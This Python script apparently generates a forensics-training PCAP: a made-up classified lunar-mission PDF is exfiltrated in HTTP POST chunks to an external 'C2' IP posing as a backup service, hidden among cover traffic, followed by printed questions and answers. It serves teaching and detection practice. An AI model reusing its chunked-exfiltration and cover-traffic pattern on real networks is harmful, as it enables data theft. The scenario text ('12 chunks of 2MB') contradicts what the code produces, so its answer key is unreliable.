#!/usr/bin/env python3
"""
Advanced Data Exfiltration Scenario - PCAP Generator
Scenario: Attacker exfiltrates classified space mission document from Artemis Space Agency
The attacker splits a PDF file into multiple chunks to avoid detection
"""

from scapy.all import *
from scapy.layers.dns import DNS, DNSQR, DNSRR
import random
import time
from reportlab.lib.pagesizes import letter
from reportlab.pdfgen import canvas
from reportlab.lib.units import inch
import io

# Disable verbose output
conf.verb = 0

print("=" * 70)
print("ARTEMIS SPACE AGENCY - DATA EXFILTRATION SCENARIO")
print("=" * 70)
print("\n[SCENARIO]")
print("An insider threat at Artemis Space Agency is exfiltrating classified")
print("mission plans to a remote server. The attacker has split the document")
print("into 12 chunks of 2MB each, sending them every 90 seconds to blend")
print("with normal traffic patterns. Your mission: analyze the PCAP, identify")
print("the exfiltration, and reconstruct the stolen document.")
print("=" * 70)

packets = []

# Network Configuration
client_ip = "10.50.25.143"  # Internal employee workstation
attacker_server = "34.242.181.224"  # External C2 server
dns_server = "8.8.8.8"
gateway = "10.50.25.1"

# Legitimate servers for normal traffic
legitimate_servers = [
    "172.217.14.206",  # Google
    "151.101.1.140",   # Reddit
    "93.184.216.34",   # Example
    "13.107.21.200",   # Microsoft
    "104.244.42.129",  # Twitter
    "52.84.150.90",    # AWS CloudFront
]

# Timestamp management
base_time = 1709820000.0  # March 7, 2024
time_offset = 0

def get_time():
    global time_offset
    time_offset += random.uniform(0.001, 0.3)
    return base_time + time_offset

# ===== CREATE THE SECRET PDF DOCUMENT =====
print("\n[+] Creating classified PDF document...")

pdf_buffer = io.BytesIO()
c = canvas.Canvas(pdf_buffer, pagesize=letter)
width, height = letter

# Page 1 - Cover
c.setFont("Helvetica-Bold", 24)
c.drawString(1.5*inch, height - 2*inch, "CLASSIFIED - TOP SECRET")
c.setFont("Helvetica-Bold", 20)
c.drawString(2*inch, height - 3*inch, "ARTEMIS LUNAR MISSION")
c.setFont("Helvetica-Bold", 18)
c.drawString(2.5*inch, height - 3.5*inch, "Final Flight Plan")
c.setFont("Helvetica", 12)
c.drawString(1*inch, height - 5*inch, "Mission Code: ARTEMIS-VII-2024")
c.drawString(1*inch, height - 5.5*inch, "Launch Date: October 15, 2024")
c.drawString(1*inch, height - 6*inch, "Destination: Lunar South Pole - Shackleton Crater")
c.drawString(1*inch, height - 6.5*inch, "Classification Level: TOP SECRET // SCI")
c.drawString(1*inch, height - 7*inch, "Document Control Number: ASA-2024-0847-TS")
c.setFont("Helvetica", 10)
c.drawString(1*inch, 1*inch, "WARNING: Unauthorized disclosure subject to criminal prosecution")
c.showPage()

# Page 2 - Mission Overview
c.setFont("Helvetica-Bold", 16)
c.drawString(1*inch, height - 1*inch, "MISSION OVERVIEW")
c.setFont("Helvetica", 11)
y = height - 1.5*inch
mission_text = [
    "The ARTEMIS-VII mission represents a critical milestone in lunar exploration.",
    "Primary objectives include:",
    "  • Establish permanent lunar base at Shackleton Crater",
    "  • Deploy advanced communication relay systems",
    "  • Conduct geological surveys for water ice deposits",
    "  • Test new life support systems for extended stays",
    "",
    "CREW MANIFEST:",
    "  Commander: Sarah Chen (NASA)",
    "  Pilot: Marcus Rodriguez (ESA)",
    "  Mission Specialist 1: Dr. Yuki Tanaka (JAXA)",
    "  Mission Specialist 2: Dr. James Morrison (CSA)",
    "",
    "LAUNCH PARAMETERS:",
    "  Vehicle: Artemis Heavy Launch System (AHLS)",
    "  Launch Window: October 15-18, 2024",
    "  Trajectory: Trans-Lunar Injection via L1 Gateway",
    "  Mission Duration: 45 days surface time",
]

for line in mission_text:
    c.drawString(1*inch, y, line)
    y -= 0.25*inch
c.showPage()

# Page 3 - Technical Specifications
c.setFont("Helvetica-Bold", 16)
c.drawString(1*inch, height - 1*inch, "TECHNICAL SPECIFICATIONS")
c.setFont("Helvetica", 11)
y = height - 1.5*inch
tech_specs = [
    "PROPULSION SYSTEMS:",
    "  • Main Engines: 4x RS-25 (512,000 lbf thrust each)",
    "  • Solid Rocket Boosters: 2x Advanced SRB (3,600,000 lbf each)",
    "  • Orbital Maneuvering System: Hypergolic propellant",
    "",
    "LIFE SUPPORT:",
    "  • O2 Generation: Electrolysis-based ECLSS",
    "  • CO2 Scrubbing: Advanced molecular sieve technology",
    "  • Water Recycling: 98% efficiency closed-loop system",
    "  • Radiation Shielding: Multi-layer composite shielding",
    "",
    "COMMUNICATION SYSTEMS:",
    "  • Primary: Ka-band deep space network",
    "  • Secondary: S-band backup system",
    "  • Emergency: UHF beacon system",
    "  • Data Rate: Up to 600 Mbps downlink",
    "",
    "NAVIGATION:",
    "  • Inertial Measurement Unit: Laser ring gyro",
    "  • Star Tracker: Quad-redundant CCD system",
    "  • LIDAR: Terrain mapping and landing assistance",
]

for line in tech_specs:
    c.drawString(1*inch, y, line)
    y -= 0.25*inch
c.showPage()

# Page 4 - Budget and Resources (The Sensitive Part)
c.setFont("Helvetica-Bold", 16)
c.drawString(1*inch, height - 1*inch, "BUDGET & RESOURCES - CLASSIFIED")
c.setFont("Helvetica", 11)
y = height - 1.5*inch
budget_info = [
    "MISSION BUDGET BREAKDOWN:",
    "  • Launch Vehicle Development: $2.8 Billion",
    "  • Lunar Lander Systems: $1.4 Billion",
    "  • Habitat Construction: $950 Million",
    "  • Life Support Systems: $600 Million",
    "  • Communication Infrastructure: $400 Million",
    "  • Crew Training & Support: $350 Million",
    "  • Contingency Fund: $500 Million",
    "  TOTAL: $7.0 Billion USD",
    "",
    "CLASSIFIED PAYLOAD INFORMATION:",
    "  • Advanced reconnaissance satellites (3 units)",
    "  • Experimental quantum communication system",
    "  • Nuclear power generator (150 kW capacity)",
    "  • Autonomous mining robots (12 units)",
    "",
    "CONTRACTOR INFORMATION:",
    "  Prime: AeroSpace Dynamics Corp",
    "  Propulsion: Blue Ridge Rocket Systems",
    "  Electronics: Quantum Tek Industries",
    "  Life Support: BioSphere Technologies Ltd",
]

for line in budget_info:
    c.drawString(1*inch, y, line)
    y -= 0.25*inch

c.setFont("Helvetica-Bold", 10)
c.setFillColorRGB(1, 0, 0)
c.drawString(1*inch, 1.5*inch, "CLASSIFIED - UNAUTHORIZED ACCESS PROHIBITED")
c.showPage()

c.save()
pdf_data = pdf_buffer.getvalue()
print(f"[✓] PDF created: {len(pdf_data)} bytes ({len(pdf_data)/1024:.2f} KB)")

# ===== SPLIT PDF INTO CHUNKS =====
CHUNK_SIZE = 2097152  # 2MB chunks (2^21 bytes)
chunks = []
for i in range(0, len(pdf_data), CHUNK_SIZE):
    chunk = pdf_data[i:i+CHUNK_SIZE]
    # Pad the last chunk if needed
    if len(chunk) < CHUNK_SIZE and i + CHUNK_SIZE < len(pdf_data):
        chunk += b'\x00' * (CHUNK_SIZE - len(chunk))
    chunks.append(chunk)

print(f"[✓] Document split into {len(chunks)} chunks of {CHUNK_SIZE} bytes each")

# ===== GENERATE NORMAL TRAFFIC (Morning Activity) =====
print("\n[+] Generating legitimate morning network activity...")

# DNS queries for legitimate services
legitimate_domains = [
    "artemis-intranet.local", "mail.artemisspace.com", "sharepoint.artemisspace.com",
    "google.com", "office365.com", "slack.com", "zoom.us", "github.com",
    "aws.amazon.com", "azure.microsoft.com", "stackoverflow.com"
]

for domain in legitimate_domains:
    sport = random.randint(50000, 60000)
    
    # DNS query
    dns_q = Ether()/IP(src=client_ip, dst=dns_server)/UDP(sport=sport, dport=53)/\
            DNS(rd=1, qd=DNSQR(qname=domain))
    dns_q.time = get_time()
    packets.append(dns_q)
    
    # DNS response
    resp_ip = random.choice(legitimate_servers)
    dns_r = Ether()/IP(src=dns_server, dst=client_ip)/UDP(sport=53, dport=sport)/\
            DNS(id=dns_q[DNS].id, qr=1, qd=DNSQR(qname=domain),
                an=DNSRR(rrname=domain, ttl=300, rdata=resp_ip))
    dns_r.time = get_time()
    packets.append(dns_r)

# Generate web browsing traffic
print("[+] Simulating employee web browsing...")
for i in range(15):
    server = random.choice(legitimate_servers)
    sport = 51000 + i
    
    # TCP handshake
    syn = Ether()/IP(src=client_ip, dst=server)/TCP(sport=sport, dport=80, flags='S', seq=1000+i*100)
    syn.time = get_time()
    packets.append(syn)
    
    syn_ack = Ether()/IP(src=server, dst=client_ip)/TCP(sport=80, dport=sport, flags='SA', seq=2000+i*100, ack=1001+i*100)
    syn_ack.time = get_time()
    packets.append(syn_ack)
    
    ack = Ether()/IP(src=client_ip, dst=server)/TCP(sport=80, dport=sport, flags='A', seq=1001+i*100, ack=2001+i*100)
    ack.time = get_time()
    packets.append(ack)
    
    # HTTP GET
    http_get = f"""GET /index.html HTTP/1.1\r
Host: server{i}.example.com\r
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r
Connection: keep-alive\r
\r
"""
    get_pkt = Ether()/IP(src=client_ip, dst=server)/TCP(sport=sport, dport=80, flags='PA', seq=1001+i*100, ack=2001+i*100)/Raw(load=http_get)
    get_pkt.time = get_time()
    packets.append(get_pkt)
    
    # HTTP Response
    http_resp = """HTTP/1.1 200 OK\r
Content-Type: text/html\r
Content-Length: 1024\r
Server: nginx/1.18.0\r
\r
<html><body>Welcome to the site</body></html>"""
    
    resp_pkt = Ether()/IP(src=server, dst=client_ip)/TCP(sport=80, dport=sport, flags='PA', seq=2001+i*100, ack=1001+i*100+len(http_get))/Raw(load=http_resp)
    resp_pkt.time = get_time()
    packets.append(resp_pkt)

# ===== DNS QUERY FOR ATTACKER SERVER =====
print("\n[+] Generating DNS query for attacker's C2 server...")
time_offset += 120  # 2 minutes later

dns_evil_q = Ether()/IP(src=client_ip, dst=dns_server)/UDP(sport=54892, dport=53)/\
             DNS(rd=1, qd=DNSQR(qname="data-backup-service.cloud"))
dns_evil_q.time = get_time()
packets.append(dns_evil_q)

dns_evil_r = Ether()/IP(src=dns_server, dst=client_ip)/UDP(sport=53, dport=54892)/\
             DNS(id=dns_evil_q[DNS].id, qr=1, qd=DNSQR(qname="data-backup-service.cloud"),
                 an=DNSRR(rrname="data-backup-service.cloud", ttl=300, rdata=attacker_server))
dns_evil_r.time = get_time()
packets.append(dns_evil_r)

# ===== DATA EXFILTRATION BEGINS =====
print("\n[!] INITIATING DATA EXFILTRATION SEQUENCE...")
print(f"[!] Target: {attacker_server}")
print(f"[!] Method: HTTP POST with multipart/form-data")
print(f"[!] Interval: 90 seconds between transmissions")
print(f"[!] Chunk size: {CHUNK_SIZE} bytes")

boundary = "29c9b0d697280692"
exfil_port = 55000

for chunk_num, chunk_data in enumerate(chunks):
    time_offset += 90  # 90 second delay between chunks
    
    print(f"[→] Exfiltrating chunk {chunk_num + 1}/{len(chunks)} ({len(chunk_data)} bytes)")
    
    # TCP handshake for each chunk transfer
    seq_base = 10000 + chunk_num * 5000
    ack_base = 20000 + chunk_num * 5000
    
    syn = Ether()/IP(src=client_ip, dst=attacker_server)/TCP(sport=exfil_port+chunk_num, dport=443, flags='S', seq=seq_base)
    syn.time = get_time()
    packets.append(syn)
    
    syn_ack = Ether()/IP(src=attacker_server, dst=client_ip)/TCP(sport=443, dport=exfil_port+chunk_num, flags='SA', seq=ack_base, ack=seq_base+1)
    syn_ack.time = get_time()
    packets.append(syn_ack)
    
    ack = Ether()/IP(src=client_ip, dst=attacker_server)/TCP(sport=exfil_port+chunk_num, dport=443, flags='A', seq=seq_base+1, ack=ack_base+1)
    ack.time = get_time()
    packets.append(ack)
    
    # Construct HTTP POST with multipart form data
    post_header = f"""POST /upload/backup HTTP/1.1\r
Host: data-backup-service.cloud\r
User-Agent: Python-urllib/3.8\r
Accept: */*\r
Content-Type: multipart/form-data; boundary={boundary}\r
Content-Length: {len(chunk_data) + 200}\r
Connection: keep-alive\r
\r
"""
    
    multipart_data = f"""--{boundary}\r
Content-Disposition: form-data; name="file"; filename="backup_{chunk_num:03d}.dat"\r
Content-Type: application/octet-stream\r
\r
""".encode() + chunk_data + f"""\r
--{boundary}--\r
""".encode()
    
    # Send POST request
    post_pkt = Ether()/IP(src=client_ip, dst=attacker_server)/TCP(sport=exfil_port+chunk_num, dport=443, flags='PA', seq=seq_base+1, ack=ack_base+1)/Raw(load=post_header.encode() + multipart_data)
    post_pkt.time = get_time()
    packets.append(post_pkt)
    
    # Server acknowledgment
    http_response = """HTTP/1.1 200 OK\r
Server: nginx/1.20.2\r
Date: Thu, 07 Mar 2024 10:30:00 GMT\r
Content-Type: application/json\r
Content-Length: 45\r
Connection: keep-alive\r
\r
{"status":"success","chunk":"%d"}""" % (chunk_num + 1)
    
    resp_pkt = Ether()/IP(src=attacker_server, dst=client_ip)/TCP(sport=443, dport=exfil_port+chunk_num, flags='PA', seq=ack_base+1, ack=seq_base+1+len(post_header.encode()+multipart_data))/Raw(load=http_response)
    resp_pkt.time = get_time()
    packets.append(resp_pkt)
    
    # FIN handshake
    fin1 = Ether()/IP(src=client_ip, dst=attacker_server)/TCP(sport=exfil_port+chunk_num, dport=443, flags='FA', seq=seq_base+1+len(post_header.encode()+multipart_data), ack=ack_base+1+len(http_response))
    fin1.time = get_time()
    packets.append(fin1)
    
    fin2 = Ether()/IP(src=attacker_server, dst=client_ip)/TCP(sport=443, dport=exfil_port+chunk_num, flags='FA', seq=ack_base+1+len(http_response), ack=seq_base+2+len(post_header.encode()+multipart_data))
    fin2.time = get_time()
    packets.append(fin2)
    
    ack_fin = Ether()/IP(src=client_ip, dst=attacker_server)/TCP(sport=exfil_port+chunk_num, dport=443, flags='A', seq=seq_base+2+len(post_header.encode()+multipart_data), ack=ack_base+2+len(http_response))
    ack_fin.time = get_time()
    packets.append(ack_fin)

# ===== MORE LEGITIMATE TRAFFIC AFTER EXFILTRATION =====
print("\n[+] Generating post-exfiltration cover traffic...")

for i in range(20):
    time_offset += random.uniform(5, 15)
    server = random.choice(legitimate_servers)
    sport = 60000 + i
    
    # Some HTTPS traffic
    syn = Ether()/IP(src=client_ip, dst=server)/TCP(sport=sport, dport=443, flags='S', seq=30000+i*100)
    syn.time = get_time()
    packets.append(syn)
    
    syn_ack = Ether()/IP(src=server, dst=client_ip)/TCP(sport=443, dport=sport, flags='SA', seq=40000+i*100, ack=30001+i*100)
    syn_ack.time = get_time()
    packets.append(syn_ack)
    
    ack = Ether()/IP(src=client_ip, dst=server)/TCP(sport=sport, dport=443, flags='A', seq=30001+i*100, ack=40001+i*100)
    ack.time = get_time()
    packets.append(ack)

# Add some ICMP traffic
print("[+] Adding ICMP and other protocol traffic...")
for i in range(10):
    time_offset += random.uniform(1, 5)
    icmp = Ether()/IP(src=client_ip, dst=random.choice(legitimate_servers))/ICMP(type=8, code=0, id=1234, seq=i)
    icmp.time = get_time()
    packets.append(icmp)
    
    icmp_reply = Ether()/IP(src=random.choice(legitimate_servers), dst=client_ip)/ICMP(type=0, code=0, id=1234, seq=i)
    icmp_reply.time = get_time()
    packets.append(icmp_reply)

# ===== WRITE PCAP FILE =====
print(f"\n[+] Writing {len(packets)} packets to artemis_exfiltration.pcap...")
wrpcap("artemis_exfiltration.pcap", packets)

# Calculate MD5 of original PDF
import hashlib
pdf_md5 = hashlib.md5(pdf_data).hexdigest()

print("\n" + "=" * 70)
print("✓ PCAP FILE GENERATED SUCCESSFULLY!")
print("=" * 70)
print(f"Filename: artemis_exfiltration.pcap")
print(f"Total packets: {len(packets)}")
print(f"Total size: ~{len(packets) * 0.5:.1f} KB")
print(f"\nDocument stats:")
print(f"  - Original PDF size: {len(pdf_data)} bytes")
print(f"  - Number of chunks: {len(chunks)}")
print(f"  - Chunk size limit: {CHUNK_SIZE} bytes")
print(f"  - Original MD5: {pdf_md5}")
print(f"\n" + "=" * 70)
print("ANALYSIS QUESTIONS:")
print("=" * 70)
print("1. What is the IP address of the exfiltration server?")
print(f"   Answer: {attacker_server}")
print("\n2. How many files did the attacker send?")
print(f"   Answer: {len(chunks)}")
print("\n3. What time interval (in seconds) between transfers?")
print("   Answer: 90")
print("\n4. What is the file size limit in bytes?")
print(f"   Answer: {CHUNK_SIZE}")
print("\n5. What is the boundary string?")
print(f"   Answer: {boundary}")
print("\n6. What is the MD5 hash of the reconstructed file?")
print(f"   Answer: {pdf_md5}")
print("\n7. What file type was exfiltrated?")
print("   Answer: pdf")
print("\n8. What is the document title?")
print("   Answer: Final Flight Plan")
print("\n9. What is the mission code?")
print("   Answer: ARTEMIS-VII-2024")
print("=" * 70)
print("\n[!] RECONSTRUCTION INSTRUCTIONS:")
print("=" * 70)
print("1. Filter packets: http.request.method == \"POST\"")
print("2. For each POST packet, export packet bytes:")
print("   - Right-click 'Media Type' section")
print("   - Export Packet Bytes")
print("   - Save as chunk_00.dat, chunk_01.dat, etc.")
print("3. Reconstruct file in terminal:")
print("   cat chunk_*.dat > artemis_mission.pdf")
print("4. Verify MD5:")
print(f"   md5sum artemis_mission.pdf")
print(f"   (should match: {pdf_md5})")
print("5. Open PDF to view classified content")
print("=" * 70)
print("\n[!] Required libraries: scapy, reportlab")
print("    Install: pip install scapy reportlab")
